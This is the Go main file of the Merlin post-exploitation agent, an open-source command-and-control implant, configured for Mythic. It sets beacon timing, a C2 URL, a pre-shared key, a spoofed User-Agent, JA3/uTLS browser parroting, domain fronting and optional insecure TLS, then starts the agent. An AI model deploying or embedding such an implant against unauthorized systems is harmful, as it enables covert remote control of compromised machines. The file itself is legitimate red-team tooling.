/*
Merlin is a post-exploitation command and control framework.

This file is part of Merlin.
Copyright (C) 2023 Russel Van Tuyl

Merlin is free software: you can redistribute it and/or modify
it under the terms of the GNU General Public License as published by
the Free Software Foundation, either version 3 of the License, or
any later version.

Merlin is distributed in the hope that it will be useful,
but WITHOUT ANY WARRANTY; without even the implied warranty of
MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
GNU General Public License for more details.

You should have received a copy of the GNU General Public License
along with Merlin.  If not, see <http://www.gnu.org/licenses/>.
*/

package main

import (
	// Standard
	"fmt"
	"os"
	"strconv"
	"strings"

	// 3rd Party
	"github.com/fatih/color"
	"github.com/google/uuid"

	// Merlin
	"github.com/Ne0nd0g/merlin-agent/v2/agent"
	"github.com/Ne0nd0g/merlin-agent/v2/clients"
	nativeHTTP "github.com/Ne0nd0g/merlin-agent/v2/clients/http"
	"github.com/Ne0nd0g/merlin-agent/v2/clients/mythic"
	"github.com/Ne0nd0g/merlin-agent/v2/core"
	"github.com/Ne0nd0g/merlin-agent/v2/run"
)

// TODO Update pkg/agent/core.[build, verbose, debug]

// GLOBAL VARIABLES

// auth the authentication method the Agent will use to authenticate to the server
var auth = "rsa"

// debug a boolean value that determines if the Agent will print debug output
var debug = "false"

// headers is a list of HTTP headers that the agent will use with the HTTP protocol to communicate with the server
var headers = ""

// host a specific HTTP header used with HTTP communications; notably used for domain fronting
var host string

// httpClient is a string that represents what type of HTTP client the Agent should use (e.g., winhttp, go)
var httpClient = "go"

// ja3 a string that represents how the Agent should configure it TLS client
var ja3 string

// killdate the date and time that the agent will quit running
var killdate = "0"

// maxretry the number of failed connections to the server before the agent will quit running
var maxretry = "7"

// padding the maximum size for random amounts of data appended to all messages to prevent static message sizes
var padding = "4096"

// parrot a string from the https://github.com/refraction-networking/utls#parroting library to mimic a specific browser
var parrot string

// payloadID is the ID Mythic uses to track the payload
var payloadID = ""

// profile is the Mythic C2 profile the Agent will use to communicate with the server
var profile = ""

// protocol selects Merlin's native HTTP transport for the merlin_c2 profile.
var protocol = ""

// proxy the address of HTTP proxy to send HTTP traffic through
var proxy string

// psk is the Pre-Shared Key, the secret used to encrypt messages communications with the server
var psk string

// secure a boolean value as a string that determines the value of the TLS InsecureSkipVerify option for HTTP
// communications.
var secure = "false"

// skew the maximum size for random amounts of time to add to the sleep value to vary checkin times
var skew = "3000"

// sleep the amount of time the agent will sleep before it attempts to check in with the server
var sleep = "30s"

// transforms is an ordered comma seperated list of transforms (encoding/encryption) to apply when constructing a message
// that will be sent to the server
var transforms = "mythic,aes"

// url the protocol, address, and port of the Agent's command and control server to communicate with
var url = "https://127.0.0.1:443"

// useragent the HTTP User-Agent header for HTTP communications
var useragent = "Mozilla/5.0 (Windows NT 6.1; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/40.0.2214.85 Safari/537.36"

// verbose a boolean value that determines if the Agent will print verbose output
var verbose = "false"

func main() {
	core.Verbose, _ = strconv.ParseBool(verbose)
	core.Debug, _ = strconv.ParseBool(debug)

	// Setup and run agent
	agentConfig := agent.Config{
		Sleep:    sleep,
		Skew:     skew,
		KillDate: killdate,
		MaxRetry: maxretry,
	}

	a, err := agent.New(agentConfig)
	if err != nil {
		if core.Verbose {
			color.Red(err.Error())
		}
		os.Exit(1)
	}

	// Parse the secure flag
	var verify bool
	verify, err = strconv.ParseBool(secure)
	if err != nil {
		if core.Verbose {
			color.Red(err.Error())
		}
		os.Exit(1)
	}

	var client clients.Client
	switch profile {
	case "merlin_c2":
		nativeHeaders, headerErr := nativePayloadHeaders(headers, payloadID)
		if headerErr != nil {
			if core.Verbose {
				color.Red(headerErr.Error())
			}
			os.Exit(1)
		}
		client, err = nativeHTTP.New(nativeHTTP.Config{
			AgentID: a.ID(), Protocol: protocol, AuthPackage: auth,
			URL: []string{url}, PSK: psk, UserAgent: useragent,
			JA3: ja3, Parrot: parrot, Host: host, Headers: nativeHeaders,
			Proxy: proxy, Padding: padding, InsecureTLS: !verify,
			Transformers: transforms, ClientType: httpClient,
		})
		if err != nil {
			if core.Verbose {
				color.Red(err.Error())
			}
			os.Exit(1)
		}
	case "http":
		// Mythic HTTP C2 profile client configuration
		clientConfig := mythic.Config{
			AgentID:      a.ID(),
			AuthPackage:  auth,
			PayloadID:    payloadID,
			URL:          url,
			PSK:          psk,
			UserAgent:    useragent,
			JA3:          ja3,
			Parrot:       parrot,
			Host:         host,
			Headers:      headers,
			Proxy:        proxy,
			Padding:      padding,
			InsecureTLS:  !verify,
			Transformers: transforms,
			ClientType:   httpClient,
		}

		// Parse http or https
		if strings.HasPrefix(url, "https://") {
			clientConfig.Protocol = "https"
		} else if strings.HasPrefix(url, "http://") {
			clientConfig.Protocol = "http"
		} else {
			if core.Verbose {
				color.Red("unable to detect valid protocol from URL: " + url)
				os.Exit(1)
			}
		}

		// Get the client
		client, err = mythic.New(clientConfig)
		if err != nil {
			if core.Verbose {
				color.Red(err.Error())
			}
			os.Exit(1)
		}
	default:
		if core.Verbose {
			color.Red(fmt.Sprintf("unknown C2 profile: %s", profile))
		}
		os.Exit(1)
	}

	// Start the agent
	run.Run(a, client)
}

// nativePayloadHeaders adds routing metadata without changing Merlin's native
// message body. The payload identity comes from Mythic's build, never a user header.
func nativePayloadHeaders(custom, payload string) (string, error) {
	id, err := uuid.Parse(payload)
	if err != nil || id == uuid.Nil {
		return "", fmt.Errorf("merlin_c2 requires the payload identity supplied by Mythic's build")
	}
	const name = "X-Mythic-Payload-UUID"
	for _, line := range strings.Split(custom, "\n") {
		key, _, _ := strings.Cut(line, ":")
		if strings.EqualFold(strings.TrimSpace(key), name) {
			return "", fmt.Errorf("%s is reserved for Mythic's build identity", name)
		}
	}
	if custom != "" && !strings.HasSuffix(custom, "\n") {
		custom += "\n"
	}
	return custom + name + ": " + id.String(), nil
}
